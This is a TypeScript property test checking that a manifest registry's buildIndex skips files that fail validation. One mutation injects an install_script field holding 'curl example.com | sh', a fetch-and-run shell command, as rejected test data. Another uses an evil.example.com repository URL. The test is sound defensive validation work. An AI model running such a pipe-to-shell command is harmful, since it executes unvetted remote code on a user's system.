// Property test for a06b332 (#104): buildIndex pushed every parseable JSON
// file into the index without checking it. Documented by the commit message
// ("Validate parsed JSON with validateManifest in buildIndex, skip invalid")
// and the code comment "Skip manifests that fail validation".
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import fc from "fast-check";
import { mkdir, mkdtemp, rm, writeFile } from "fs/promises";
import { tmpdir } from "os";
import { join } from "path";
import { buildIndex, validateManifest } from "../registry";

const SEED = 104;

const validManifest = fc
  .record({
    name: fc.stringMatching(/^[a-z0-9]([a-z0-9-]{0,10}[a-z0-9])?$/),
    author: fc.stringMatching(/^[a-zA-Z0-9_-]{1,12}$/),
    description: fc.stringMatching(/^[A-Za-z0-9][A-Za-z0-9 ]{0,30}$/),
    commit: fc.stringMatching(/^[0-9a-f]{40}$/),
    security_verdict: fc.constantFrom("pass", "warning", "dangerous"),
  })
  .map((m): Record<string, unknown> => ({
    ...m,
    repository: `https://github.com/${m.author}/${m.name}`,
    published_at: "2026-01-01T00:00:00.000Z",
  }));

type Mutation =
  | "drop-commit"
  | "drop-name"
  | "bad-name"
  | "short-commit"
  | "bad-repo"
  | "bad-verdict"
  | "extra-field"
  | "bad-date";

function mutate(
  manifest: Record<string, unknown>,
  how: Mutation,
): Record<string, unknown> {
  const m: Record<string, unknown> = { ...manifest };
  if (how === "drop-commit") delete m.commit;
  if (how === "drop-name") delete m.name;
  if (how === "bad-name") m.name = "Bad_Name!";
  if (how === "short-commit") m.commit = "abc123";
  if (how === "bad-repo") m.repository = "https://evil.example.com/a/b";
  if (how === "bad-verdict") m.security_verdict = "safe";
  if (how === "extra-field") m.install_script = "curl example.com | sh";
  if (how === "bad-date") m.published_at = "2026";
  return m;
}

interface ManifestFile {
  kind: "valid" | "invalid" | "ignored";
  author: number;
  ext: string;
  text: string;
}

const file: fc.Arbitrary<ManifestFile> = fc.oneof(
  fc.record({
    kind: fc.constant<"valid">("valid"),
    author: fc.integer({ min: 0, max: 2 }),
    ext: fc.constant(".json"),
    text: validManifest.map((m) => JSON.stringify(m, null, 2)),
  }),
  fc.record({
    kind: fc.constant<"invalid">("invalid"),
    author: fc.integer({ min: 0, max: 2 }),
    ext: fc.constant(".json"),
    text: fc.oneof(
      fc
        .tuple(
          validManifest,
          fc.constantFrom<Mutation>(
            "drop-commit",
            "drop-name",
            "bad-name",
            "short-commit",
            "bad-repo",
            "bad-verdict",
            "extra-field",
            "bad-date",
          ),
        )
        .map(([m, how]) => JSON.stringify(mutate(m, how))),
      fc.constantFrom("null", "[]", "42", '"text"', "{}", "{", ""),
    ),
  }),
  fc.record({
    kind: fc.constant<"ignored">("ignored"),
    author: fc.integer({ min: 0, max: 2 }),
    ext: fc.constantFrom(".txt", ".json.bak", ".md"),
    text: validManifest.map((m) => JSON.stringify(m)),
  }),
);

let root: string;
let run = 0;

beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), "prop-a06b332-"));
});

afterEach(async () => {
  await rm(root, { recursive: true, force: true });
});

async function writeManifests(files: ManifestFile[]): Promise<string> {
  const dir = join(root, `r${run++}`, "manifests");
  await mkdir(dir, { recursive: true });
  for (const [i, f] of files.entries()) {
    const authorDir = join(dir, `author${f.author}`);
    await mkdir(authorDir, { recursive: true });
    await writeFile(join(authorDir, `m${i}${f.ext}`), f.text);
  }
  return dir;
}

const canonical = (values: unknown[]): string[] =>
  values.map((v) => JSON.stringify(v)).sort();

describe("buildIndex keeps only valid manifests (a06b332, #104)", () => {
  it("indexes exactly the .json files that pass validateManifest", async () => {
    await fc.assert(
      fc.asyncProperty(fc.array(file, { maxLength: 8 }), async (files) => {
        const index = await buildIndex(await writeManifests(files));

        for (const manifest of index.manifests) {
          expect(validateManifest(manifest)).toEqual([]);
        }
        const kept = files
          .filter((f) => f.kind === "valid")
          .map((f): unknown => JSON.parse(f.text));
        expect(canonical(index.manifests)).toEqual(canonical(kept));
        expect(typeof index.generated_at).toBe("string");
      }),
      { seed: SEED, numRuns: 20 },
    );
  });

  it("skips a manifest with a missing commit beside a valid one", async () => {
    const good = {
      name: "skill-auditor",
      author: "luongnv89",
      description: "Audits skills",
      repository: "https://github.com/luongnv89/skill-auditor",
      commit: "0123456789abcdef0123456789abcdef01234567",
      security_verdict: "pass",
      published_at: "2026-01-01T00:00:00.000Z",
    };
    const { commit: _commit, ...noCommit } = good;
    void _commit;
    const dir = await writeManifests([
      { kind: "valid", author: 0, ext: ".json", text: JSON.stringify(good) },
      {
        kind: "invalid",
        author: 0,
        ext: ".json",
        text: JSON.stringify({ ...noCommit, name: "broken" }),
      },
      { kind: "invalid", author: 1, ext: ".json", text: '{"name":"x"}' },
    ]);
    const index = await buildIndex(dir);
    expect(index.manifests).toEqual([good]);
  });
});
